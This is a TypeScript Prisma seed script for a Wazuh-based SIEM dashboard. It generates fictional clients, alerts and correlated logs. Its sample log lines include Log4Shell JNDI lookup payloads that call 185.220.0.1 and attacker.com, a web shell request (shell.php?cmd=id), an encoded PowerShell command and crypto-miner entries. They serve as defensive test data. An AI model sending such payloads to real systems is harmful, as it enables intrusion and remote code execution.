/**
 * prisma/seed.ts
 * ──────────────────────────────────────────────────────────────────────────────
 * Run with:
 *   npx prisma db seed
 */

import { PrismaClient, AlertStatus, Severity, SourceType, CorrelationType, ContractStatus } from '@prisma/client';
import { Pool } from 'pg';
import { PrismaPg } from '@prisma/adapter-pg';

const connectionString = process.env.DATABASE_URL;
const pool = new Pool({ connectionString });
const adapter = new PrismaPg(pool);
const prisma = new PrismaClient({ adapter });

// ─── Helpers ──────────────────────────────────────────────────────────────────

const rand    = (a: number, b: number) => Math.floor(Math.random() * (b - a + 1)) + a;
const pick    = <T>(arr: T[]): T => arr[rand(0, arr.length - 1)];
const randIp  = () => `${rand(1,254)}.${rand(0,255)}.${rand(0,255)}.${rand(1,254)}`;
const randSeq = (): string => `${Math.floor(Date.now() / 1000) - rand(0, 604800)}.${rand(100000, 9999999)}`;
const ago     = (ms: number) => new Date(Date.now() - ms);

// ─── Client seeds ─────────────────────────────────────────────────────────────

const CLIENT_SEEDS = [
  {
    slug:            'acme-corp',
    name:            'Acme Corporation',
    shortName:       'Acme',
    industry:        'Manufacturing',
    color:           '#CB5229',
    contactName:     'John Smith',
    contactEmail:    'john.smith@acme-corp.com',
    contactPhone:    '+1-555-0101',
    contractStatus:  ContractStatus.active,
    contractStart:   new Date('2024-01-01'),
    kafkaTopic:      'wazuh-alerts-acme-corp',
    opensearchIndex: 'wazuh-alerts-acme-corp-*',
    vpnCidr:         '10.10.1.0/24',
    fluentbitConfig: { input: { tag: 'wazuh.acme-corp' }, output: { topics: 'wazuh-alerts-acme-corp' } },
    isActive:        true,
  },
  {
    slug:            'bank-dz',
    name:            'Banque DZ',
    shortName:       'BankDZ',
    industry:        'Financial Services',
    color:           '#F0BC2C',
    contactName:     'Karim Benzara',
    contactEmail:    'k.benzara@bank-dz.dz',
    contactPhone:    '+213-555-0202',
    contractStatus:  ContractStatus.active,
    contractStart:   new Date('2024-02-15'),
    kafkaTopic:      'wazuh-alerts-bank-dz',
    opensearchIndex: 'wazuh-alerts-bank-dz-*',
    vpnCidr:         '10.10.2.0/24',
    fluentbitConfig: { input: { tag: 'wazuh.bank-dz' }, output: { topics: 'wazuh-alerts-bank-dz' } },
    isActive:        true,
  },
  {
    slug:            'gov-agency',
    name:            'Government Agency',
    shortName:       'GovAg',
    industry:        'Public Sector',
    color:           '#1AABBA',
    contactName:     'Marie Dubois',
    contactEmail:    'm.dubois@gov-agency.fr',
    contractStatus:  ContractStatus.active,
    contractStart:   new Date('2024-03-01'),
    kafkaTopic:      'wazuh-alerts-gov-agency',
    opensearchIndex: 'wazuh-alerts-gov-agency-*',
    vpnCidr:         '10.10.3.0/24',
    fluentbitConfig: { input: { tag: 'wazuh.gov-agency' }, output: { topics: 'wazuh-alerts-gov-agency' } },
    isActive:        true,
  },
  {
    slug:            'startup-x',
    name:            'Startup X',
    shortName:       'StartupX',
    industry:        'Technology',
    color:           '#10B981',
    contactName:     'Alex Martin',
    contactEmail:    'alex@startup-x.io',
    contractStatus:  ContractStatus.trial,
    contractStart:   new Date('2024-11-01'),
    contractEnd:     new Date('2025-02-01'),
    kafkaTopic:      'wazuh-alerts-startup-x',
    opensearchIndex: 'wazuh-alerts-startup-x-*',
    vpnCidr:         '10.10.4.0/24',
    fluentbitConfig: { input: { tag: 'wazuh.startup-x' }, output: { topics: 'wazuh-alerts-startup-x' } },
    isActive:        true,
  },
  {
    slug:            'retail-co',
    name:            'Retail Co',
    shortName:       'Retail',
    industry:        'Retail & E-commerce',
    color:           '#8B5CF6',
    contactName:     'Sophie Laurent',
    contactEmail:    's.laurent@retail-co.fr',
    contactPhone:    '+33-555-0505',
    contractStatus:  ContractStatus.active,
    contractStart:   new Date('2024-04-01'),
    kafkaTopic:      'wazuh-alerts-retail-co',
    opensearchIndex: 'wazuh-alerts-retail-co-*',
    vpnCidr:         '10.10.5.0/24',
    fluentbitConfig: { input: { tag: 'wazuh.retail-co' }, output: { topics: 'wazuh-alerts-retail-co' } },
    isActive:        true,
  },
];

// ─── Static data ──────────────────────────────────────────────────────────────

const CLIENTS     = ['acme-corp', 'bank-dz', 'gov-agency', 'startup-x', 'retail-co'];
const MANAGERS    = ['wazuh-manager-01', 'wazuh-server', 'wazuhserver'];
const AGENT_NAMES = ['web-prod-01', 'db-master', 'api-gw-02', 'worker-03', 'bastion-host', 'ldap-srv', 'vpn-gw', 'win-dc-01', 'win-workstation-12'];
const MONTHS      = ['Jan','Feb','Mar','Apr','May','Jun','Jul','Aug','Sep','Oct','Nov','Dec'];

const RULE_DEFINITIONS = [
  {
    id: '5720', level: 12,
    description: 'Multiple SSH authentication failures (brute force)',
    groups: ['authentication', 'sshd', 'invalid_login'],
    decoderName: 'sshd', decoderParent: undefined, isWindows: false,
    mitre: { id: ['T1110.001'], tactic: ['Credential Access'], technique: ['Brute Force: Password Guessing'] },
    pci_dss: ['10.2.4', '10.2.5'], nist_800_53: ['AC.7', 'AU.14'],
    gdpr: ['IV_35.7.d', 'IV_32.2'], tsc: ['CC6.1', 'CC6.8'],
  },
  {
    id: '60020', level: 15,
    description: 'Mimikatz-like LSASS access detected',
    groups: ['windows', 'credential_access', 'attack'],
    decoderName: 'windows_eventchannel', isWindows: true,
    mitre: { id: ['T1003.001'], tactic: ['Credential Access'], technique: ['OS Credential Dumping: LSASS Memory'] },
    pci_dss: ['11.4'], nist_800_53: ['SI.4'], tsc: ['CC6.1', 'CC6.8', 'CC7.2', 'CC7.3'],
  },
  {
    id: '31120', level: 13,
    description: 'Log4Shell exploitation attempt',
    groups: ['web', 'exploit', 'attack'],
    decoderName: 'web-accesslog', isWindows: false,
    mitre: { id: ['T1190'], tactic: ['Initial Access'], technique: ['Exploit Public-Facing Application'] },
    pci_dss: ['11.4', '6.5'], gdpr: ['IV_35.7.d'], nist_800_53: ['SI.4', 'SI.2'],
  },
  {
    id: '555', level: 15,
    description: 'Ransomware behavior — mass file modification detected',
    groups: ['malware', 'fim', 'attack'],
    decoderName: 'ossec', isWindows: false,
    mitre: { id: ['T1486'], tactic: ['Impact'], technique: ['Data Encrypted for Impact'] },
    pci_dss: ['11.4'], gdpr: ['IV_35.7.d'], tsc: ['CC7.2', 'CC7.3'],
  },
  {
    id: '4152', level: 8,
    description: 'Port scan detected from external IP',
    groups: ['firewall', 'network', 'scan'],
    decoderName: 'iptables', isWindows: false,
    mitre: { id: ['T1046'], tactic: ['Discovery'], technique: ['Network Service Discovery'] },
    nist_800_53: ['SI.4'],
  },
  {
    id: '31106', level: 11,
    description: 'Web shell upload detected',
    groups: ['web', 'persistence', 'attack'],
    decoderName: 'web-accesslog', isWindows: false,
    mitre: { id: ['T1505.003'], tactic: ['Persistence'], technique: ['Server Software Component: Web Shell'] },
    pci_dss: ['11.4', '6.5'], nist_800_53: ['SI.4'],
  },
  {
    id: '60010', level: 12,
    description: 'PowerShell encoded command executed',
    groups: ['windows', 'execution', 'attack'],
    decoderName: 'windows_eventchannel', isWindows: true,
    mitre: { id: ['T1059.001'], tactic: ['Execution'], technique: ['Command and Scripting Interpreter: PowerShell'] },
    pci_dss: ['11.4'], tsc: ['CC6.8', 'CC7.2'],
  },
  {
    id: '80792', level: 10,
    description: '/etc/passwd modified by non-root process',
    groups: ['linux', 'fim', 'syscheck'],
    decoderName: 'ossec', isWindows: false,
    mitre: { id: ['T1098'], tactic: ['Persistence'], technique: ['Account Manipulation'] },
    pci_dss: ['11.5', '10.5'], gdpr: ['IV_32.2'],
  },
  {
    id: '92100', level: 10,
    description: 'Crypto-miner process detected',
    groups: ['malware', 'impact'],
    decoderName: 'ossec', isWindows: false,
    mitre: { id: ['T1496'], tactic: ['Impact'], technique: ['Resource Hijacking'] },
    nist_800_53: ['SI.4'],
  },
  {
    id: '40101', level: 12,
    description: 'System user successfully logged in to the system',
    groups: ['syslog', 'attacks', 'invalid_login'],
    decoderName: 'sshd', isWindows: false,
    mitre: { id: ['T1078'], tactic: ['Defense Evasion', 'Persistence', 'Privilege Escalation', 'Initial Access'], technique: ['Valid Accounts'] },
    pci_dss: ['10.2.4', '10.2.5'], gdpr: ['IV_35.7.d', 'IV_32.2'],
    hipaa: ['164.312.b'], nist_800_53: ['AU.14', 'AC.7'], tsc: ['CC6.1', 'CC6.8', 'CC7.2', 'CC7.3'],
  },
  {
    id: '2501', level: 5,
    description: 'User login failed (PAM)',
    groups: ['authentication', 'pam'],
    decoderName: 'pam', decoderParent: 'pam', isWindows: false,
    pci_dss: ['10.2.4', '10.2.5'], gdpr: ['IV_35.7.d'],
  },
  {
    id: '550', level: 7,
    description: 'Integrity checksum changed',
    groups: ['ossec', 'syscheck', 'syscheck_entry_modified'],
    decoderName: 'ossec', isWindows: false,
    pci_dss: ['11.5'], gdpr: ['IV_32.2'], nist_800_53: ['SI.7'],
  },
];

const RAW_LOG_TEMPLATES: Record<string, string[]> = {
  '5720': [
    'Dec 15 03:42:11 web-prod-01 sshd[12345]: Failed password for invalid user admin from 185.220.101.12 port 43210 ssh2',
    'Dec 15 03:42:13 web-prod-01 sshd[12345]: Failed password for root from 185.220.101.12 port 43211 ssh2',
    'Dec 15 03:42:15 web-prod-01 sshd[12345]: error: maximum authentication attempts exceeded for invalid user admin from 185.220.101.12 port 43212 ssh2 [preauth]',
  ],
  '60020': [
    'System[4688]: A new process has been created. Subject: Security ID: S-1-5-18 Process Information: New Process Name: C:\\Users\\john\\AppData\\Local\\Temp\\m64.exe',
    'Security[10]: Process Open: Target: lsass.exe GrantedAccess: 0x1fffff',
  ],
  '31120': [
    '192.168.0.50 - - [15/Dec/2024:03:44:11 +0000] "GET / HTTP/1.1" 200 1234 "-" "${jndi:ldap://185.220.0.1/exploit}"',
    '10.0.0.5 - - [15/Dec/2024:04:01:22 +0000] "POST /api/search HTTP/1.1" 500 - "-" "Mozilla/5.0 ${jndi:dns://attacker.com/log4j}"',
  ],
  '555': [
    'ossec: Integrity checksum changed for: /home/john/Documents/report.docx',
    'ossec: FIM inode changed: /home/john/Desktop/budget.xlsx renamed to /home/john/Desktop/budget.xlsx.locked',
    'ossec: FIM mass change detected: 47 files modified in /home/john/ within 10 seconds',
  ],
  '31106': [
    '10.4.0.22 - - [14/Nov/2024:09:12:44 +0000] "POST /upload.php HTTP/1.1" 200 512 "-" "curl/7.68.0"',
    '10.4.0.22 - - [14/Nov/2024:09:12:51 +0000] "GET /uploads/shell.php?cmd=id HTTP/1.1" 200 42 "-" "curl/7.68.0"',
  ],
  '60010': [
    'WinEvtLog: Security: AUDIT_SUCCESS(4688): powershell.exe -EncodedCommand JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0AA==',
  ],
  '80792': [
    'ossec: File added to the database: /etc/passwd',
    'ossec: Integrity checksum changed for: /etc/passwd Old md5sum was: "abc123". New md5sum is: "def456".',
  ],
  '4152': [
    'kernel: [UFW BLOCK] IN=eth0 OUT= SRC=185.220.101.47 DST=10.0.0.1 PROTO=TCP SPT=49812 DPT=22 SYN',
    'Dec 15 03:50:01 bastion-host kernel: [UFW BLOCK] IN=eth0 SRC=45.142.212.100 DST=10.0.0.1 PROTO=TCP DPT=3389 SYN',
  ],
  '92100': [
    'Dec 15 10:11:02 worker-03 systemd[1]: xmrig.service: Started XMRig CPU miner',
    'Dec 15 10:11:05 worker-03 kernel: xmrig[8821]: stratum+tcp://pool.minexmr.com:443',
  ],
  '40101': [
    'May 20 12:00:52 ubuntulab2204 sshd[11279]: Accepted password for john.doe from 172.28.8.190 port 55348 ssh2',
    'May 20 14:33:01 api-gw-02 sshd[3312]: Accepted publickey for deploy from 10.10.0.5 port 60122 ssh2',
  ],
  '2501': [
    'Dec 15 08:02:17 ldap-srv sshd[2201]: pam_unix(sshd:auth): authentication failure; uid=0 euid=0 tty=ssh ruser= rhost=192.168.1.50 user=admin',
  ],
  '550': [
    'ossec: Integrity checksum changed for: /etc/shadow Old md5sum was: "e10adc39". New md5sum is: "d8578edf".',
  ],
};

// ─── Derived helpers ──────────────────────────────────────────────────────────

function makeSeverity(level: number): Severity {
  if (level === 15) return Severity.critical;
  if (level >= 10)  return Severity.high;
  if (level >= 7)   return Severity.medium;
  if (level >= 4)   return Severity.low;
  return Severity.info;
}

function makeSourceType(groups: string[]): SourceType {
  if (groups.includes('firewall') || groups.includes('network')) return SourceType.firewall;
  if (groups.includes('windows') || groups.includes('linux'))    return SourceType.endpoint;
  if (groups.includes('authentication') || groups.includes('sshd') || groups.includes('pam')) return SourceType.auth;
  if (groups.includes('exploit') || groups.includes('malware'))  return SourceType.ids;
  if (groups.includes('web'))                                    return SourceType.waf;
  return SourceType.endpoint;
}

function makeData(ruleId: string, srcIp: string, dstIp: string): Record<string, string> {
  const port    = () => String(rand(1024, 65535));
  const dstPort = () => String(pick([22, 80, 443, 3306, 5432, 8080, 3389, 445]));
  const user    = () => pick(['admin', 'root', 'john.doe', 'svc-backup', 'ubuntu', 'deploy', 'jenkins']);

  const payloads: Record<string, Record<string, string>> = {
    '5720':  { srcip: srcIp, srcport: port(), dstport: '22', dstip: dstIp },
    '60020': { srcip: srcIp, TargetImage: 'C:\\Windows\\System32\\lsass.exe', GrantedAccess: '0x1fffff' },
    '31120': { srcip: srcIp, url: '/api/v1/search', protocol: 'GET', status: '200' },
    '31106': { srcip: srcIp, url: '/uploads/shell.php', protocol: 'POST', status: '200' },
    '60010': { srcip: srcIp, CommandLine: 'powershell.exe -EncodedCommand JABjAGwA...' },
    '555':   { file: pick(['/home/john/Documents', '/var/www/html', '/home/john/Desktop']), mode: 'realtime' },
    '4152':  { srcip: srcIp, dstip: dstIp, srcport: port(), dstport: dstPort(), protocol: 'TCP' },
    '80792': { file: '/etc/passwd' },
    '92100': { srcip: srcIp, process: 'xmrig', pid: String(rand(1000, 9999)) },
    '40101': { srcip: srcIp, dstport: '22', user: user() },
    '2501':  { srcip: srcIp, user: user(), tty: 'ssh' },
    '550':   { file: pick(['/etc/shadow', '/etc/passwd', '/etc/hosts', '/var/www/html/index.php']) },
  };
  return payloads[ruleId] ?? { srcip: srcIp };
}

function fmtSyslog(d: Date): string {
  return `${MONTHS[d.getMonth()]} ${String(d.getDate()).padStart(2,' ')} ${String(d.getHours()).padStart(2,'0')}:${String(d.getMinutes()).padStart(2,'0')}:${String(d.getSeconds()).padStart(2,'0')}`;
}

// ─── Alert builder ────────────────────────────────────────────────────────────

interface AlertSeed {
  id:              string;
  wazuhTimestamp:  string;
  timestamp:       Date;
  clientId:        string;
  ruleId:          string;
  ruleLevel:       number;
  ruleDescription: string;
  ruleGroups:      string[];
  ruleFiredtimes:  number;
  ruleMail:        boolean;
  severity:        Severity;
  sourceType:      SourceType;
  mitreTechniqueId?:  string;
  mitreTactic?:       string;
  mitreTechnique?:    string;
  compliancePciDss:    string[];
  complianceGdpr:      string[];
  complianceNist80053: string[];
  complianceHipaa:     string[];
  complianceTsc:       string[];
  agentId:   string;
  agentName: string;
  agentIp:   string;
  managerName:    string;
  decoderName:    string;
  decoderParent?: string;
  predecoderProgramName?: string;
  predecoderTimestamp?:   string;
  predecoderHostname?:    string;
  srcIp?:   string;
  srcPort?: string;
  dstIp?:   string;
  dstPort?: string;
  geoCountryName?:    string;
  geoCountryIsoCode?: string;
  geoCityName?:       string;
  geoRegionName?:     string;
  geoLat?: number;
  geoLon?: number;
  location:  string;
  fullLog:   string;
  data:      Record<string, string>;
  status:    AlertStatus;
  assignee?: string;
  notes:     string;
  escalated: boolean;
  createdAt: Date;
  updatedAt: Date;
}

function buildAlert(): AlertSeed {
  const ruleDef   = pick([...RULE_DEFINITIONS]);
  const clientId  = pick(CLIENTS);
  const agentId   = String(rand(1, 50)).padStart(3, '0');
  const agentName = pick(AGENT_NAMES);
  const agentIp   = `10.${rand(0,10)}.${rand(0,10)}.${rand(1,254)}`;
  const srcIp     = randIp();
  const ts        = ago(rand(0, 86400000 * 7));
  const alertId   = randSeq();
  const data      = makeData(ruleDef.id, srcIp, agentIp);

  const GEO_POOL = [
    { country_name: 'Russia',      country_iso_code: 'RU', city_name: 'Moscow',    region_name: 'Moscow Oblast',   lat: 55.7558, lon: 37.6173 },
    { country_name: 'China',       country_iso_code: 'CN', city_name: 'Shanghai',  region_name: 'Shanghai',        lat: 31.2304, lon: 121.4737 },
    { country_name: 'Iran',        country_iso_code: 'IR', city_name: 'Tehran',    region_name: 'Tehran Province', lat: 35.6892, lon: 51.3890 },
    { country_name: 'Netherlands', country_iso_code: 'NL', city_name: 'Amsterdam', region_name: 'North Holland',   lat: 52.3676, lon: 4.9041 },
    { country_name: 'Romania',     country_iso_code: 'RO', city_name: 'Bucharest', region_name: 'Ilfov',           lat: 44.4268, lon: 26.1025 },
    { country_name: 'Nigeria',     country_iso_code: 'NG', city_name: 'Lagos',     region_name: 'Lagos State',     lat: 6.5244,  lon: 3.3792 },
    { country_name: 'North Korea', country_iso_code: 'KP', city_name: 'Pyongyang', region_name: 'Pyongyang',       lat: 39.0392, lon: 125.7625 },
  ];
  const geo = pick(GEO_POOL);

  const preDec = !ruleDef.isWindows ? {
    predecoderProgramName: pick(['sshd', 'sudo', 'pam_unix', 'kernel', 'systemd', 'ossec']),
    predecoderTimestamp:   fmtSyslog(ts),
    predecoderHostname:    agentName,
  } : {};

  const assignees = [undefined, undefined, 'alice@soc.io', 'bob@soc.io'];

  return {
    id:             alertId,
    wazuhTimestamp: ts.toISOString(),
    timestamp:      ts,
    clientId,

    ruleId:          ruleDef.id,
    ruleLevel:       ruleDef.level,
    ruleDescription: ruleDef.description,
    ruleGroups:      [...ruleDef.groups],
    ruleFiredtimes:  rand(1, 15),
    ruleMail:        ruleDef.level >= 12,

    severity:   makeSeverity(ruleDef.level),
    sourceType: makeSourceType([...ruleDef.groups]),

    mitreTechniqueId: (ruleDef as any).mitre?.id[0],
    mitreTactic:      (ruleDef as any).mitre?.tactic[0],
    mitreTechnique:   (ruleDef as any).mitre?.technique[0],

    compliancePciDss:    [...(('pci_dss'     in ruleDef ? ruleDef.pci_dss     : undefined) ?? [])],
    complianceGdpr:      [...(('gdpr'        in ruleDef ? ruleDef.gdpr        : undefined) ?? [])],
    complianceNist80053: [...(('nist_800_53' in ruleDef ? ruleDef.nist_800_53 : undefined) ?? [])],
    complianceHipaa:     [...(('hipaa'       in ruleDef ? ruleDef.hipaa       : undefined) ?? [])],
    complianceTsc:       [...(('tsc'         in ruleDef ? ruleDef.tsc         : undefined) ?? [])],

    agentId,
    agentName,
    agentIp,
    managerName: pick(MANAGERS),

    decoderName:   ruleDef.decoderName,
    decoderParent: ('decoderParent' in ruleDef) ? ruleDef.decoderParent as string : undefined,

    ...preDec,

    srcIp:   data.srcip,
    srcPort: data.srcport,
    dstIp:   data.dstip,
    dstPort: data.dstport,

    geoCountryName:    geo.country_name,
    geoCountryIsoCode: geo.country_iso_code,
    geoCityName:       geo.city_name,
    geoRegionName:     geo.region_name,
    geoLat:            geo.lat + (Math.random() - 0.5) * 2,
    geoLon:            geo.lon + (Math.random() - 0.5) * 2,

    location: pick([
      '/var/log/auth.log', '/var/log/syslog', '/var/log/nginx/access.log',
      '/var/log/apache2/access.log', 'WinEvtLog:Security', 'WinEvtLog:Application',
      'journald', '/var/ossec/logs/active-responses.log',
    ]),

    fullLog: pick(RAW_LOG_TEMPLATES[ruleDef.id] ?? [`Generic event from agent ${agentName} src=${srcIp}`]),

    data,
    status:    pick(['new', 'new', 'new', 'investigating', 'resolved', 'false_positive'] as AlertStatus[]),
    assignee:  pick(assignees),
    notes:     '',
    escalated: false,
    createdAt: ts,
    updatedAt: ts,
  };
}

// ─── Log builder ──────────────────────────────────────────────────────────────

interface LogSeed {
  id:              string;
  wazuhTimestamp:  string;
  timestamp:       Date;
  alertId:         string;
  correlationType: CorrelationType;
  ruleId:          string;
  ruleLevel:       number;
  ruleDescription: string;
  ruleGroups:      string[];
  ruleFiredtimes:  number;
  ruleMail:        boolean;
  agentId:   string;
  agentName: string;
  agentIp:   string;
  managerName:    string;
  decoderName:    string;
  decoderParent?: string;
  predecoderProgramName?: string;
  predecoderTimestamp?:   string;
  predecoderHostname?:    string;
  srcIp?:   string;
  location: string;
  fullLog:  string;
  data:     Record<string, string>;
}

function buildLogsForAlert(alert: AlertSeed): LogSeed[] {
  const alertTime = alert.timestamp.getTime();
  const agentName = alert.agentName;
  const srcIp     = alert.srcIp ?? '0.0.0.0';

  const trigger: LogSeed = {
    id:              `${Math.floor(alertTime / 1000)}.${rand(100, 999)}`,
    wazuhTimestamp:  alert.timestamp.toISOString(),
    timestamp:       alert.timestamp,
    alertId:         alert.id,
    correlationType: CorrelationType.trigger,
    ruleId:          alert.ruleId,
    ruleLevel:       alert.ruleLevel,
    ruleDescription: alert.ruleDescription,
    ruleGroups:      alert.ruleGroups,
    ruleFiredtimes:  1,
    ruleMail:        alert.ruleMail,
    agentId:         alert.agentId,
    agentName,
    agentIp:         alert.agentIp,
    managerName:     alert.managerName,
    decoderName:     alert.decoderName,
    decoderParent:   alert.decoderParent,
    predecoderProgramName: alert.predecoderProgramName,
    predecoderTimestamp:   alert.predecoderTimestamp,
    predecoderHostname:    alert.predecoderHostname,
    srcIp,
    location: alert.location,
    fullLog:  alert.fullLog,
    data:     { ...alert.data },
  };

  const contextLogs: LogSeed[] = Array.from({ length: rand(2, 4) }).map(() => {
    const d = new Date(alertTime - rand(60000, 300000));
    return {
      id:              `${Math.floor(d.getTime() / 1000)}.${rand(100, 999)}`,
      wazuhTimestamp:  d.toISOString(),
      timestamp:       d,
      alertId:         alert.id,
      correlationType: CorrelationType.context,
      ruleId:          String(rand(1000, 4099)),
      ruleLevel:       rand(1, 5),
      ruleDescription: pick(['Normal user logon', 'Process started', 'File accessed', 'DNS query', 'Service started', 'Cron job executed']),
      ruleGroups:      ['syslog'],
      ruleFiredtimes:  1,
      ruleMail:        false,
      agentId:         alert.agentId,
      agentName,
      agentIp:         alert.agentIp,
      managerName:     alert.managerName,
      decoderName:     pick(['sshd', 'pam', 'ossec', 'syslog']),
      predecoderProgramName: pick(['sshd', 'sudo', 'bash', 'cron', 'systemd']),
      predecoderTimestamp:   fmtSyslog(d),
      predecoderHostname:    agentName,
      srcIp,
      location: alert.location,
      fullLog:  pick([
        `${fmtSyslog(d)} ${agentName} sshd[${rand(1000,9999)}]: Connection from ${srcIp} port ${rand(1024,65535)}`,
        `${fmtSyslog(d)} ${agentName} sudo: user : TTY=pts/0 ; PWD=/home/user ; USER=root ; COMMAND=/bin/bash`,
        `${fmtSyslog(d)} ${agentName} CRON[${rand(1000,9999)}]: (root) CMD (/usr/bin/backup.sh)`,
        `${fmtSyslog(d)} ${agentName} kernel: [UFW BLOCK] IN=eth0 SRC=${srcIp} DST=${alert.agentIp} PROTO=TCP`,
      ]),
      data: { srcip: srcIp, user: alert.data.user ?? 'unknown' },
    };
  });

  const relatedLogs: LogSeed[] = Array.from({ length: rand(1, 2) }).map(() => {
    const d          = new Date(alertTime - rand(0, 600000));
    const otherAgent = pick(['proxy-01', 'vpn-gw', 'mail-srv', 'win-dc-01']);
    const dstIp      = randIp();
    return {
      id:              `${Math.floor(d.getTime() / 1000)}.${rand(100, 999)}`,
      wazuhTimestamp:  d.toISOString(),
      timestamp:       d,
      alertId:         alert.id,
      correlationType: CorrelationType.related,
      ruleId:          String(rand(4100, 4200)),
      ruleLevel:       rand(3, 7),
      ruleDescription: 'Connection from suspicious source IP',
      ruleGroups:      ['firewall', 'network'],
      ruleFiredtimes:  1,
      ruleMail:        false,
      agentId:         String(rand(51, 99)).padStart(3, '0'),
      agentName:       otherAgent,
      agentIp:         randIp(),
      managerName:     alert.managerName,
      decoderName:     'iptables',
      predecoderProgramName: 'kernel',
      predecoderTimestamp:   fmtSyslog(d),
      predecoderHostname:    otherAgent,
      srcIp,
      location: 'firewall-syslog',
      fullLog:  `${fmtSyslog(d)} ${otherAgent} kernel: [UFW BLOCK] IN=eth0 SRC=${srcIp} DST=${dstIp} PROTO=TCP DPT=${rand(1,65535)} SYN`,
      data:     { srcip: srcIp, dstip: dstIp, dstport: String(rand(1, 65535)), protocol: 'TCP' },
    };
  });

  return [trigger, ...contextLogs, ...relatedLogs];
}

// ─── Main ─────────────────────────────────────────────────────────────────────

async function main() {
  console.log('🌱  Seeding SIEM database...');

  // Wipe in correct FK order
  await prisma.log.deleteMany();
  await prisma.alert.deleteMany();
  await prisma.client.deleteMany();
  console.log('   Cleared existing data.');

  // 1. Seed clients first (alerts FK → client.slug)
  console.log('   Inserting 5 clients...');
  await prisma.client.createMany({ data: CLIENT_SEEDS, skipDuplicates: true });
  console.log('   Clients inserted.');

  // 2. Generate alerts
  const alertSeeds: AlertSeed[] = Array.from({ length: 80 }).map(buildAlert);

  const seen = new Set<string>();
  const unique = alertSeeds.filter(a => {
    if (seen.has(a.id)) return false;
    seen.add(a.id);
    return true;
  });

  console.log(`   Inserting ${unique.length} alerts...`);
  await prisma.alert.createMany({ data: unique, skipDuplicates: true });

  // 3. Generate logs
  const allLogs: LogSeed[] = unique.flatMap(buildLogsForAlert);

  const seenLogs = new Set<string>();
  const uniqueLogs = allLogs.filter(l => {
    if (seenLogs.has(l.id)) return false;
    seenLogs.add(l.id);
    return true;
  });

  console.log(`   Inserting ${uniqueLogs.length} correlated logs...`);

  const CHUNK = 200;
  for (let i = 0; i < uniqueLogs.length; i += CHUNK) {
    await prisma.log.createMany({
      data: uniqueLogs.slice(i, i + CHUNK),
      skipDuplicates: true,
    });
  }

  console.log('✅  Seed complete.');
  console.log(`   Clients: 5`);
  console.log(`   Alerts:  ${unique.length}`);
  console.log(`   Logs:    ${uniqueLogs.length}`);
}

main()
  .catch(e => { console.error(e); process.exit(1); })
  .finally(() => prisma.$disconnect());